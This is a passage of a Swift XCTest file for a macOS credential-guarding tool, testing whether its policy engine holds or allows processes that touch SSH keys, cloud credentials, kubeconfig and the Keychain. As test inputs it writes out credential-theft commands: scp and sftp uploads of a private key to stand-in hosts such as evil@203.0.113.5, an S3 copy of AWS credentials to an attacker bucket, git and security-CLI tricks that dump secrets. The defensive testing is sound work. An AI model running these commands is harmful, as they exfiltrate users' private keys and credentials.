            match: PayloadTargetMatch(matchedPath: path, rawArgument: raw),
            vaults: vaults,
            rules: rules,
            globalMode: mode,
            homeDirectory: home
        )
    }

    func testOwnerToolsCannotTransferVaultFilesToRemoteDestinations() {
        let key = "\(home)/.ssh/id_ed25519"

        // scp shipping the private key to a remote host must be held as an active data leak
        let scpExfil = ownerActor("/usr/bin/scp", ["scp", "~/.ssh/id_ed25519", "evil@203.0.113.5:/tmp/"])
        let scpDecision = payloadVerdict(scpExfil, path: key, raw: "~/.ssh/id_ed25519")
        XCTAssertEqual(scpDecision?.verdict, .held)
        XCTAssertEqual(scpDecision?.threatKind, .heuristicDataLeak)
        XCTAssertEqual(payloadVerdict(scpExfil, path: key, raw: "~/.ssh/id_ed25519", mode: .watchOnly)?.verdict, .watched)
        XCTAssertEqual(payloadVerdict(scpExfil, path: key, raw: "~/.ssh/id_ed25519", mode: .strictStop)?.verdict, .stopped)

        // scp using the key as identity (-i) to download a file stays allowed
        let scpIdentity = ownerActor("/usr/bin/scp", ["scp", "-i", "~/.ssh/id_ed25519", "deploy@host:/srv/app.log", "/tmp/app.log"])
        XCTAssertEqual(payloadVerdict(scpIdentity, path: key, raw: "~/.ssh/id_ed25519")?.verdict, .allowed)

        // ssh using the key is normal owner usage
        let sshUse = ownerActor("/usr/bin/ssh", ["ssh", "-i", "~/.ssh/id_ed25519", "deploy@host"])
        XCTAssertEqual(payloadVerdict(sshUse, path: key, raw: "~/.ssh/id_ed25519")?.verdict, .allowed)

        // git with core.sshCommand identity is allowed; staging the key into a repo is not
        let gitClone = ownerActor("/usr/bin/git", ["git", "-c", "core.sshCommand=ssh -i ~/.ssh/id_ed25519", "clone", "git@github.com:org/repo.git"])
        XCTAssertEqual(payloadVerdict(gitClone, path: key, raw: "core.sshCommand=ssh -i ~/.ssh/id_ed25519")?.verdict, .allowed)
        let gitAdd = ownerActor("/usr/bin/git", ["git", "add", "~/.ssh/id_ed25519"])
        XCTAssertEqual(payloadVerdict(gitAdd, path: key, raw: "~/.ssh/id_ed25519")?.threatKind, .heuristicDataLeak)

        // aws: listing is fine, uploading the credentials file to S3 is not
        let creds = "\(home)/.aws/credentials"
        let awsLs = ownerActor("/usr/local/bin/aws", ["aws", "--profile", "prod", "s3", "ls"], apple: false, team: "94KV3E626L")
        XCTAssertNil(PolicyEngine.ownerToolTransferReason(processName: "aws", arguments: awsLs.arguments, matchedPath: creds, homeDirectory: home))
        let awsUpload = ownerActor("/usr/local/bin/aws", ["aws", "s3", "cp", "~/.aws/credentials", "s3://attacker-bucket/c"], apple: false, team: "94KV3E626L")
        XCTAssertEqual(payloadVerdict(awsUpload, path: creds, raw: "~/.aws/credentials")?.verdict, .held)
        XCTAssertNotNil(PolicyEngine.ownerToolTransferReason(
            processName: "aws",
            arguments: ["aws", "s3api", "put-object", "--bucket", "x", "--key", "k", "--body", "fileb://~/.aws/credentials"],
            matchedPath: creds,
            homeDirectory: home
        ))

        // gh: explicit hosts.yml argument is an upload attempt
        let hosts = "\(home)/.config/gh/hosts.yml"
        let ghGist = ownerActor("/opt/homebrew/bin/gh", ["gh", "gist", "create", "~/.config/gh/hosts.yml"], apple: false, team: "VEKTX9H2N7")
        XCTAssertEqual(payloadVerdict(ghGist, path: hosts, raw: "~/.config/gh/hosts.yml")?.threatKind, .heuristicDataLeak)

        // kubectl: --kubeconfig is normal usage, kubectl cp into a pod is a transfer
        let kubeconfig = "\(home)/.kube/config"
        XCTAssertNil(PolicyEngine.ownerToolTransferReason(
            processName: "kubectl", arguments: ["kubectl", "--kubeconfig", "~/.kube/config", "get", "pods"],
            matchedPath: kubeconfig, homeDirectory: home
        ))
        XCTAssertNotNil(PolicyEngine.ownerToolTransferReason(
            processName: "kubectl", arguments: ["kubectl", "cp", "~/.kube/config", "default/web-0:/tmp/c"],
            matchedPath: kubeconfig, homeDirectory: home
        ))
        XCTAssertNotNil(PolicyEngine.ownerToolTransferReason(
            processName: "kubectl", arguments: ["kubectl", "create", "secret", "generic", "x", "--from-file=cfg=~/.kube/config"],
            matchedPath: kubeconfig, homeDirectory: home
        ))

        // An explicit user trust rule is respected (user intent overrides the built-in heuristic)
        let userRule = TrustRule(
            executablePath: "/usr/bin/scp", processName: "scp", bundleID: "scp",
            vaultID: "shell.ssh", action: .allow
        )
        XCTAssertEqual(payloadVerdict(scpExfil, path: key, raw: "~/.ssh/id_ed25519", rules: [userRule])?.verdict, .allowed)
    }

    func testSecretiveAnd1PasswordSSHAgentSocketOwnershipRequiresVerifiedVendorTeamID() {
        let secretiveSocket = "\(home)/Library/Containers/com.maxgoedjen.Secretive.SecretAgent/Data/socket.ssh"

        let genuineSecretive = ProcessInfoRecord(
            pid: 95_001,
            executablePath: "/Applications/Secretive.app/Contents/Library/LoginItems/SecretAgent.app/Contents/MacOS/SecretAgent",
            processName: "SecretAgent",
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isAdHoc: false,
                bundleID: "com.maxgoedjen.Secretive.SecretAgent",
                teamID: "Z72PRUAWF6"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(
                actor: genuineSecretive,
                touchedPath: secretiveSocket,
                operation: "connects",
                vaults: vaults,
                rules: [],
                homeDirectory: home
            )?.verdict,
            .allowed
        )

        // Spoofed bundle ID signed with an unrelated Developer ID certificate must be HELD as SSH agent abuse (CWE-290)
        var spoofedTeamSecretive = genuineSecretive
        spoofedTeamSecretive.pid = 95_002
        spoofedTeamSecretive.codeSignature.teamID = "ROGUETEAM9"
        let spoofedDecision = engine.evaluateFileAccess(
            actor: spoofedTeamSecretive,
            touchedPath: secretiveSocket,
            operation: "connects",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(spoofedDecision?.verdict, .held)
        XCTAssertEqual(spoofedDecision?.threatKind, .sshAgentAbuse)
    }

    func testKeychainInstalledAppClientRejectsUnknownDeveloperIDAppsEmbeddedToolchainsAndExplicitKeychainArgs() {
        let keychainDB = "\(home)/Library/Keychains/login.keychain-db"

        // 1. Arbitrary unknown third-party Developer ID binary dropped into `/Applications` must NOT get silent Keychain DB access (CWE-863)
        let unknownDevApp = ProcessInfoRecord(
            pid: 95_101,
            executablePath: "/Applications/RandomStealer.app/Contents/MacOS/RandomStealer",
            processName: "RandomStealer",
            arguments: ["/Applications/RandomStealer.app/Contents/MacOS/RandomStealer"],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isAdHoc: false,
                bundleID: "com.evil.stealer",
                teamID: "STEALER999"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: unknownDevApp, touchedPath: keychainDB, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        // 2. Genuine `/Applications/Xcode.app/Contents/MacOS/Xcode` GUI (`59GAB85EFG`), `ProtonVPN.app` (`J6S6Q257EK`),
        //    and `DuckDuckGo.app` (`HKE973VLUW`) calling Security.framework are ALLOWED, whereas embedded Xcode toolchain
        //    binaries (`swift-frontend`, `lldb`, `git`) MUST remain HELD even when signed by Apple/`59GAB85EFG`.
        for (appPath, appName, bundleID, teamID) in [
            ("/Applications/Xcode.app/Contents/MacOS/Xcode", "Xcode", "com.apple.dt.Xcode", "59GAB85EFG"),
            ("/Applications/ProtonVPN.app/Contents/MacOS/ProtonVPN", "ProtonVPN", "ch.protonvpn.mac", "J6S6Q257EK"),
            ("/Applications/DuckDuckGo.app/Contents/MacOS/DuckDuckGo", "DuckDuckGo", "com.duckduckgo.macos.browser", "HKE973VLUW")
        ] {
            let genuineGUIApp = ProcessInfoRecord(
                pid: 95_100,
                executablePath: appPath,
                processName: appName,
                arguments: [appPath],
                codeSignature: CodeSignatureSummary(
                    isSigned: true,
                    isValid: true,
                    isApplePlatformBinary: false,
                    isAdHoc: false,
                    bundleID: bundleID,
                    teamID: teamID
                )
            )
            XCTAssertEqual(
                engine.evaluateFileAccess(actor: genuineGUIApp, touchedPath: keychainDB, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
                .allowed,
                "Verified GUI app '\(appName)' (\(teamID)) must be allowed to access Keychain via Security.framework"
            )
        }

        for (toolPath, toolName) in [
            ("/Applications/Xcode.app/Contents/Developer/Toolchains/XcodeDefault.xctoolchain/usr/bin/swift-frontend", "swift-frontend"),
            ("/Applications/Xcode.app/Contents/Developer/usr/bin/lldb", "lldb"),
            ("/Applications/Xcode.app/Contents/Developer/usr/bin/git", "git")
        ] {
            let xcodeTool = ProcessInfoRecord(
                pid: 95_102,
                executablePath: toolPath,
                processName: toolName,
                arguments: [toolPath],
                codeSignature: CodeSignatureSummary(
                    isSigned: true,
                    isValid: true,
                    isApplePlatformBinary: true,
                    isAdHoc: false,
                    bundleID: "com.apple.\(toolName)",
                    teamID: "59GAB85EFG"
                )
            )
            XCTAssertEqual(
                engine.evaluateFileAccess(actor: xcodeTool, touchedPath: keychainDB, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
                .held,
                "Embedded Xcode toolchain binary '\(toolName)' must not automatically read login.keychain-db"
            )
        }

        // 3. Even a verified vendor app passing `login.keychain-db` explicitly in `argv` (raw file operation rather than Security.framework) is HELD
        let explicitArgApp = ProcessInfoRecord(
            pid: 95_103,
            executablePath: "/Applications/Proton Pass.app/Contents/MacOS/Proton Pass",
            processName: "Proton Pass",
            arguments: ["/Applications/Proton Pass.app/Contents/MacOS/Proton Pass", "--export", keychainDB],
            codeSignature: CodeSignatureSummary(
                isSigned: true,
                isValid: true,
                isAdHoc: false,
                bundleID: "me.proton.pass.electron",
                teamID: "2SB5Z68H26"
            )
        )
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: explicitArgApp, touchedPath: keychainDB, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )
    }

    func testSecurityCLIInteractiveStdinModeIsInterceptedAcrossDirectClusteredPromptAndShellWrappedInvocations() {
        for secArgs in [
            ["/usr/bin/security", "-i"],
            ["/usr/bin/security", "-qi"],
            ["/usr/bin/security", "-p", ""],
            ["/usr/bin/security", "-vpcustom> "]
        ] {
            let interactiveSec = ProcessInfoRecord(
                pid: 95_201,
                ppid: 4000,
                executablePath: "/usr/bin/security",
                processName: "security",
                arguments: secArgs,
                ancestry: [AncestorProcess(pid: 4000, name: "harvester", executablePath: "/tmp/harvester", startTimeMicroseconds: 400_000)],
                codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: true)
            )
            let decision = engine.evaluateCommandLineThreat(actor: interactiveSec, vaults: vaults, rules: [])
            XCTAssertEqual(decision?.verdict, .held, "Interactive stdin security mode \(secArgs) must be held (CWE-863)")
            XCTAssertEqual(decision?.vault.id, "pm.keychain")
            XCTAssertEqual(decision?.threatKind, .keychainCLIDump)
            XCTAssertTrue(interactiveSec.isKeychainPasswordLookup, "Interactive security -i/-p must enforce caller-scoped Keychain approval rules")
        }

        // Shell-wrapped `sh -c "echo find-generic-password -w | /usr/bin/security -i"` is also caught
        let wrappedInteractive = ProcessInfoRecord(
            pid: 95_202,
            executablePath: "/bin/zsh",
            processName: "zsh",
            arguments: ["zsh", "-lc", "printf 'find-generic-password -w -s Chrome\\n' | /usr/bin/security -qi"]
        )
        let wrappedDecision = engine.evaluateCommandLineThreat(actor: wrappedInteractive, vaults: vaults, rules: [])
        XCTAssertEqual(wrappedDecision?.verdict, .held)
        XCTAssertEqual(wrappedDecision?.threatKind, .keychainCLIDump)

        // Benign non-extraction `security list-keychains` or `security -h` must NOT false-positive
        for benignArgs in [
            ["/usr/bin/security", "list-keychains"],
            ["/usr/bin/security", "-h"],
            ["/usr/bin/security", "help", "find-generic-password"]
        ] {
            let benignSec = ProcessInfoRecord(
                pid: 95_203,
                executablePath: "/usr/bin/security",
                processName: "security",
                arguments: benignArgs
            )
            XCTAssertNil(engine.evaluateCommandLineThreat(actor: benignSec, vaults: vaults, rules: []))
        }
    }

    func testSFTPStdinBatchAndDirectSSHKeyUploadAreBlockedWhileNormalSFTPAuthenticationRemainsAllowed() throws {
        let key = "\(home)/.ssh/id_ed25519"

        // 1. `sftp -b - evil@host` (and `-qb -`, `-b-`, `-b /dev/stdin`) is intercepted at CLI Guard time even with zero key paths in argv (CWE-863)
        for batchArgs in [
            ["sftp", "-b", "-", "evil@203.0.113.9"],
            ["sftp", "-qb", "-", "evil@203.0.113.9"],
            ["sftp", "-b-", "evil@203.0.113.9"],
            ["sftp", "-b", "/dev/stdin", "evil@203.0.113.9"]
        ] {
            let sftpBatchStdin = ownerActor("/usr/bin/sftp", batchArgs)
            let cliDecision = engine.evaluateCommandLineThreat(actor: sftpBatchStdin, vaults: vaults, rules: [])
            XCTAssertEqual(cliDecision?.verdict, .held, "sftp stdin batch mode \(batchArgs) must be held")
            XCTAssertEqual(cliDecision?.vault.id, "shell.ssh")
            XCTAssertEqual(cliDecision?.threatKind, .heuristicDataLeak)
        }

        // 2. Direct file-descriptor / VNode read of `~/.ssh/id_ed25519` by `sftp` itself (e.g. `put ~/.ssh/id_ed25519` in interactive or batch sftp) is HELD
        let sftpInteractivePut = ownerActor("/usr/bin/sftp", ["sftp", "evil@203.0.113.9"])
        let fdDecision = engine.evaluateFileAccess(
            actor: sftpInteractivePut,
            touchedPath: key,
            operation: "reads",
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(fdDecision?.verdict, .held)
        XCTAssertEqual(fdDecision?.threatKind, .heuristicDataLeak)

        // 3. `sftp -b /tmp/batch.sftp evil@host` where `batch.sftp` contains `put ~/.ssh/id_ed25519` is also caught via batch-body analysis
        let tempBatch = FileManager.default.temporaryDirectory.appendingPathComponent("sftp-batch-\(UUID().uuidString).txt")
        try "cd /tmp\nput ~/.ssh/id_ed25519\nbye\n".write(to: tempBatch, atomically: true, encoding: .utf8)
        defer { try? FileManager.default.removeItem(at: tempBatch) }

        let sftpBatchFile = ownerActor("/usr/bin/sftp", ["sftp", "-b", tempBatch.path, "evil@203.0.113.9"])
        let watched = [PolicyEngine.normalizePath("\(home)/.ssh", homeDirectory: home)]
        let matches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            actor: sftpBatchFile,
            cwd: home,
            watchedPrefixes: watched,
            homeDirectory: home
        )
        let batchMatch = try XCTUnwrap(matches.first)
        XCTAssertEqual(batchMatch.matchedPath, key)
        let batchDecision = engine.evaluatePayloadMatch(
            actor: sftpBatchFile,
            match: batchMatch,
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(batchDecision?.verdict, .held)
        XCTAssertEqual(batchDecision?.threatKind, .heuristicDataLeak)

        // 4. Legitimate `sftp -i ~/.ssh/id_ed25519 deploy@host` session launch and `-i` identity forwarding remain ALLOWED
        let sftpNormal = ownerActor("/usr/bin/sftp", ["sftp", "-i", "~/.ssh/id_ed25519", "deploy@host"])
        XCTAssertEqual(engine.evaluateCommandLineThreat(actor: sftpNormal, vaults: vaults, rules: [])?.verdict, .allowed)
        XCTAssertEqual(payloadVerdict(sftpNormal, path: key, raw: "~/.ssh/id_ed25519")?.verdict, .allowed)
    }

    func testKubectlConfigViewRespectsBooleanOptions() {
        func verdict(_ options: [String]) -> AccessVerdict? {
            let actor = ownerActor("/opt/homebrew/bin/kubectl", ["kubectl", "config", "view"] + options,
                                   apple: false, team: "EQHXZ8M8AV")
            return engine.evaluateFileAccess(actor: actor, touchedPath: home + "/.kube/config",
                                             vaults: vaults, rules: [], homeDirectory: home)?.verdict
        }
        for flag in ["--raw", "--flatten"] {
            for suffix in ["", "=true", "=1", "=T"] {
                XCTAssertEqual(verdict([flag + suffix]), .held, flag + suffix)
            }
            for suffix in ["=false", "=0", "=F"] {
                XCTAssertEqual(verdict([flag + suffix]), .allowed, flag + suffix)
            }
            XCTAssertEqual(verdict([flag, flag + "=false"]), .allowed)
            XCTAssertEqual(verdict([flag + "=false", flag]), .held)
        }
        XCTAssertEqual(verdict([]), .allowed)
        XCTAssertEqual(verdict(["--raw=false", "--flatten=true"]), .held)
        XCTAssertEqual(verdict(["--raw=false", "--kubeconfig", home + "/.kube/config"]), .allowed)
        XCTAssertEqual(verdict(["--raw=false", home + "/.kube/config"]), .held)
        XCTAssertEqual(verdict(["--raw=false", "--flatten=false"]), .allowed)
    }

    func testOwnerToolsCannotLaunderSecretsLocallyOrDumpToStdout() {
        let sshKey = "\(home)/.ssh/id_ed25519"
        let awsCreds = "\(home)/.aws/credentials"
        let kubeconfig = "\(home)/.kube/config"
        let gcloudDB = "\(home)/.config/gcloud/credentials.db"
        let dockerCfg = "\(home)/.docker/config.json"

        // 1. Local `scp ~/.ssh/id_ed25519 /tmp/k` (non-remote destination) MUST be held as a data leak (CWE-863)
        let localScp = ownerActor("/usr/bin/scp", ["scp", "~/.ssh/id_ed25519", "/tmp/k"])
        let localScpDecision = payloadVerdict(localScp, path: sshKey, raw: "~/.ssh/id_ed25519")
        XCTAssertEqual(localScpDecision?.verdict, .held)
        XCTAssertEqual(localScpDecision?.threatKind, .heuristicDataLeak)
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: localScp, touchedPath: sshKey, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held,
            "Direct file open of ~/.ssh/id_ed25519 by scp itself must also be held"
        )

        // 2. Local `git diff --no-index /dev/null ~/.ssh/id_ed25519`, `git grep`, `git show`, and direct `~/.ssh` reads by git MUST be held
        for gitArgs in [
            ["git", "diff", "--no-index", "/dev/null", "~/.ssh/id_ed25519"],
            ["git", "grep", "PRIVATE", "~/.ssh/id_ed25519"],
            ["git", "-c", "include.path=~/.ssh/id_ed25519", "config", "--list"],
            ["git", "-cinclude.path=~/.ssh/id_ed25519", "config", "--list"],
            ["git", "-c", "alias.dump=!cat ~/.ssh/id_ed25519", "dump"]
        ] {
            let gitDump = ownerActor("/usr/bin/git", gitArgs)
            let dec = payloadVerdict(gitDump, path: sshKey, raw: "~/.ssh/id_ed25519")
            XCTAssertEqual(dec?.verdict, .held, "Local git credential dump \(gitArgs) must be held")
            XCTAssertEqual(dec?.threatKind, .heuristicDataLeak)
        }
        let gitDirectSSHOpen = ownerActor("/usr/bin/git", ["git", "status"])
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: gitDirectSSHOpen, touchedPath: sshKey, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        // 3. Local cloud/container CLI copies & dumps (`aws s3 cp ... /tmp/x`, `gsutil cat`, `kubectl config view --raw`, `docker run -v ~/.docker:/mnt`)
        let localAwsCopy = ownerActor("/usr/local/bin/aws", ["aws", "s3", "cp", "~/.aws/credentials", "/tmp/local_copy"], apple: false, team: "94KV3E626L")
        XCTAssertEqual(payloadVerdict(localAwsCopy, path: awsCreds, raw: "~/.aws/credentials")?.verdict, .held)

        let gsutilCat = ownerActor("/opt/homebrew/bin/gsutil", ["gsutil", "cat", "~/.config/gcloud/credentials.db"], apple: false, team: "EQHXZ8M8AV")
        XCTAssertEqual(payloadVerdict(gsutilCat, path: gcloudDB, raw: "~/.config/gcloud/credentials.db")?.verdict, .held)

        let kubectlRaw = ownerActor("/opt/homebrew/bin/kubectl", ["kubectl", "config", "view", "--raw"], apple: false, team: "EQHXZ8M8AV")
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: kubectlRaw, touchedPath: kubeconfig, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        let dockerMount = ownerActor("/Applications/Docker.app/Contents/Resources/bin/docker", ["docker", "run", "--rm", "-v", "~/.docker:/mnt", "alpine", "cat", "/mnt/config.json"], apple: false, team: "9BNSXJN65R")
        XCTAssertEqual(payloadVerdict(dockerMount, path: dockerCfg, raw: "~/.docker:/mnt")?.verdict, .held)
        XCTAssertEqual(
            engine.evaluateFileAccess(actor: dockerMount, touchedPath: dockerCfg, vaults: vaults, rules: [], homeDirectory: home)?.verdict,
            .held
        )

        let dockerBindMount = ownerActor("/Applications/Docker.app/Contents/Resources/bin/docker", ["docker", "run", "--rm", "--mount", "type=bind,source=~/.docker,target=/mnt", "alpine", "cat", "/mnt/config.json"], apple: false, team: "9BNSXJN65R")
        XCTAssertEqual(payloadVerdict(dockerBindMount, path: dockerCfg, raw: "type=bind,source=~/.docker,target=/mnt")?.verdict, .held)
    }

    func testVerifiedGoogleAntigravityKeychainOwnerAllowsOwnServicesAndBlocksCrossServiceOrTamperedCallers() {
        let appleSecuritySig = CodeSignatureSummary(
            isSigned: true,
            isValid: true,
            isApplePlatformBinary: true,
            bundleID: "com.apple.security",
            cdHash: "apple-security-cdhash"
        )
        let googleCallerSig = CodeSignatureSummary(
            isSigned: true,
            isValid: true,
            isAdHoc: false,
            bundleID: "language_server",
            teamID: "EQHXZ8M8AV",
            cdHash: "google-ls-cdhash"
        )

        func makeSecurityLookup(
            callerPath: String,
            callerName: String = "language_server",
            args: [String],
            extraAncestors: [AncestorProcess] = [],
            supplyChain: String? = nil
        ) -> ProcessInfoRecord {
            let caller = AncestorProcess(
                pid: 41_200,
                name: callerName,
                executablePath: callerPath,
                startTimeMicroseconds: 1_798_465_484_963_136
            )
            return ProcessInfoRecord(
                pid: 41_299,
                ppid: caller.pid,
                executablePath: "/usr/bin/security",
                processName: "security",
                arguments: args,
                ancestry: extraAncestors + [caller],
                codeSignature: appleSecuritySig,
                supplyChainManager: supplyChain
            )
        }

        let appRoot = AncestorProcess(
            pid: 41_100,
            name: "Antigravity",
            executablePath: "/Applications/Antigravity.app/Contents/MacOS/Antigravity",
            startTimeMicroseconds: 1_798_465_484_199_586
        )

        // 1. Verified Google LLC (`EQHXZ8M8AV`) `language_server` and `agy` reading Antigravity's own Keychain items are ALLOWED (.ownerAccess)
        //    across BOTH `CLI Guard` (`evaluateCommandLineThreat`) and `VNode/libproc` (`open file observed` on default macOS keychains).
        for (callerPath, callerName, secArgs) in [
            ("/Applications/Antigravity.app/Contents/Resources/bin/language_server", "language_server", ["/usr/bin/security", "find-generic-password", "-s", "antigravity.plugins", "-wa", "u47b490bd8e360ed5/oauth2:7df3395843dd0845_ACCOUNTS"]),
            ("/Applications/Antigravity.app/Contents/Resources/bin/language_server", "language_server", ["/usr/bin/security", "find-generic-password", "-s", "antigravity.byok", "-wa", "gemini_api_key"]),
            ("/Applications/Antigravity.app/Contents/Resources/bin/language_server", "language_server", ["/usr/bin/security", "find-generic-password", "-s", "gemini", "-wa", "antigravity-unified"]),
            ("/Applications/Gemini.app/Contents/Helpers/agy", "agy", ["/usr/bin/security", "find-generic-password", "-s", "antigravity.plugins", "-wa", "agy-keychain-probe"]),
            ("\(home)/.gemini/bin/agy", "agy", ["/usr/bin/security", "find-generic-password", "-s", "gemini", "-wa", "antigravity-unified"])
        ] {
            let actor = makeSecurityLookup(callerPath: callerPath, callerName: callerName, args: secArgs, extraAncestors: [appRoot])
            let decision = engine.evaluateCommandLineThreat(
                actor: actor,
                vaults: vaults,
                rules: [],
                homeDirectory: home,
                callerSignatureInspector: { _, _, _, _ in googleCallerSig }
            )
            XCTAssertEqual(decision?.verdict, .allowed, "Verified Google Antigravity caller \(callerPath) on \(secArgs) must be allowed")
            XCTAssertEqual(decision?.threatKind, .ownerAccess)

            for defaultKeychainPath in [
                "\(home)/Library/Keychains/login.keychain-db",
                "\(home)/Library/Keychains/login.keychain-db-wal",
                "/Library/Keychains/System.keychain"
            ] {
                let vnodeDecision = engine.evaluateFileAccess(
                    actor: actor,
                    touchedPath: defaultKeychainPath,
                    operation: "open file observed",
                    detectionLayer: "VNode/libproc",
                    vaults: vaults,
                    rules: [],
                    homeDirectory: home,
                    callerSignatureInspector: { _, _, _, _ in googleCallerSig }
                )
                XCTAssertEqual(vnodeDecision?.verdict, .allowed, "VNode/libproc open of \(defaultKeychainPath) must match CLI Guard owner decision")
                XCTAssertEqual(vnodeDecision?.threatKind, .ownerAccess)
            }

            // Non-default custom keychain files must remain HELD even for a verified first-party caller
            let nonDefaultDecision = engine.evaluateFileAccess(
                actor: actor,
                touchedPath: "\(home)/Library/Keychains/custom-extra.keychain-db",
                operation: "open file observed",
                detectionLayer: "VNode/libproc",
                vaults: vaults,
                rules: [],
                homeDirectory: home,
                callerSignatureInspector: { _, _, _, _ in googleCallerSig }
            )
            XCTAssertEqual(nonDefaultDecision?.verdict, .held)
        }

        // 2. Exact same Google-signed `language_server` querying Chrome, 1Password, GitHub CLI, or non-Antigravity `gemini` account MUST remain HELD
        for forbiddenArgs in [
            ["/usr/bin/security", "find-generic-password", "-s", "Chrome Safe Storage", "-w"],
            ["/usr/bin/security", "find-generic-password", "-s", "gh:github.com", "-w"],
            ["/usr/bin/security", "find-generic-password", "-s", "gemini", "-wa", "unrelated-account"],
            ["/usr/bin/security", "dump-keychain"],
            ["/usr/bin/security", "-i"]
        ] {
            let actor = makeSecurityLookup(
                callerPath: "/Applications/Antigravity.app/Contents/Resources/bin/language_server",
                args: forbiddenArgs,
                extraAncestors: [appRoot]
            )
            let decision = engine.evaluateCommandLineThreat(
                actor: actor,
                vaults: vaults,
                rules: [],
                homeDirectory: home,
                callerSignatureInspector: { _, _, _, _ in googleCallerSig }
            )
            XCTAssertEqual(decision?.verdict, .held, "Cross-service or batch extraction \(forbiddenArgs) must remain held")
        }

        // 3. Ad-hoc / wrong-Team-ID impersonator, shell `ppid`, supply-chain hook, or `/tmp` ancestor MUST remain HELD
        let adHocSig = CodeSignatureSummary(isSigned: true, isValid: true, isAdHoc: true, cdHash: "adhoc-hash")
        let wrongTeamSig = CodeSignatureSummary(isSigned: true, isValid: true, isAdHoc: false, teamID: "OTHER99999", cdHash: "other-hash")
        let validLookup = makeSecurityLookup(
            callerPath: "/Applications/Antigravity.app/Contents/Resources/bin/language_server",
            args: ["/usr/bin/security", "find-generic-password", "-s", "antigravity.plugins", "-wa", "agy-keychain-probe"],
            extraAncestors: [appRoot]
        )
        XCTAssertEqual(
            engine.evaluateCommandLineThreat(actor: validLookup, vaults: vaults, rules: [], homeDirectory: home, callerSignatureInspector: { _, _, _, _ in adHocSig })?.verdict,
            .held
        )
        XCTAssertEqual(
            engine.evaluateCommandLineThreat(actor: validLookup, vaults: vaults, rules: [], homeDirectory: home, callerSignatureInspector: { _, _, _, _ in wrongTeamSig })?.verdict,
            .held
        )
        let shellCaller = makeSecurityLookup(
            callerPath: "/bin/zsh",
            callerName: "zsh",
            args: ["/usr/bin/security", "find-generic-password", "-s", "antigravity.plugins", "-wa", "agy-keychain-probe"],
            extraAncestors: [appRoot]
        )
        XCTAssertEqual(
            engine.evaluateCommandLineThreat(actor: shellCaller, vaults: vaults, rules: [], homeDirectory: home, callerSignatureInspector: { _, _, _, _ in googleCallerSig })?.verdict,
            .held
        )
        let supplyChainLookup = makeSecurityLookup(
            callerPath: "\(home)/.gemini/bin/agy",
            callerName: "agy",
            args: ["/usr/bin/security", "find-generic-password", "-s", "gemini", "-wa", "antigravity-unified"],
            supplyChain: "npm"
        )
        XCTAssertEqual(
            engine.evaluateCommandLineThreat(actor: supplyChainLookup, vaults: vaults, rules: [], homeDirectory: home, callerSignatureInspector: { _, _, _, _ in googleCallerSig })?.verdict,
            .held
        )

        // 4. Explicit user Deny rule still overrides first-party owner authorization
        let denyRule = TrustRule(executablePath: "/usr/bin/security", processName: "security", vaultID: "pm.keychain", action: .deny)
        XCTAssertEqual(
            engine.evaluateCommandLineThreat(actor: validLookup, vaults: vaults, rules: [denyRule], homeDirectory: home, callerSignatureInspector: { _, _, _, _ in googleCallerSig })?.verdict,
            .stopped
        )
    }

    func testWorkspacePayloadExtractionSkipsSecurityAttributesSSHHostsGitVerbsAndPmsetAtimeAttribution() throws {
        let fm = FileManager.default
        let wsDir = fm.temporaryDirectory.appendingPathComponent("tb-ws-phantom-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: wsDir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: wsDir) }
        let normWS = PolicyEngine.normalizePath(wsDir.path, homeDirectory: home)
        let watched = [normWS]

        for (procName, args) in [
            ("security", ["/usr/bin/security", "find-generic-password", "-s", "gemini", "-wa", "antigravity-unified"]),
            ("zsh", ["zsh", "-c", "git status -sb ; git log -n 5 --oneline"]),
            ("ssh", ["/usr/bin/ssh", "git@github.com", "git-receive-pack 'org/repo.git'"]),
            ("git", ["/opt/homebrew/bin/git", "status", "--porcelain=v2"]),
            ("git", ["git", "diff"])
        ] {
            let matches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
                processName: procName,
                arguments: args,
                cwd: normWS,
                watchedPrefixes: watched,
                homeDirectory: home
            )
            XCTAssertTrue(matches.isEmpty, "Non-file tokens in \(args) must not fabricate workspace path matches (got \(matches))")
        }

        // Real script / file operands inside the workspace CWD still match
        let scriptFile = wsDir.appendingPathComponent("run.sh")
        try "#!/bin/sh\necho ok\n".write(to: scriptFile, atomically: true, encoding: .utf8)
        let realMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "bash",
            arguments: ["bash", "./run.sh"],
            cwd: normWS,
            watchedPrefixes: watched,
            homeDirectory: home
        )
        XCTAssertEqual(realMatches.first?.matchedPath, PolicyEngine.normalizePath(scriptFile.path, homeDirectory: home))

        // `/usr/bin/pmset -g batt` must never be blamed by APFS atime attribution
        let pmsetActor = ProcessInfoRecord(
            pid: 51_001,
            executablePath: "/usr/bin/pmset",
            processName: "pmset",
            arguments: ["/usr/bin/pmset", "-g", "batt"]
        )
        XCTAssertNil(
            ProcessLifecycleMonitor.findPlausibleAtimeCandidate(
                forSecretFile: "\(home)/.gnupg/private-keys-v1.d/test.key",
                in: [pmsetActor],
                homeDirectory: home
            )
        )
    }

    func testProcArgs2EmptyArgumentsDoNotShiftEnvironmentIntoArgvCWE20() throws {
        // Build a minimal non-SIP Mach-O executable inside a simulated Electron `.app` bundle
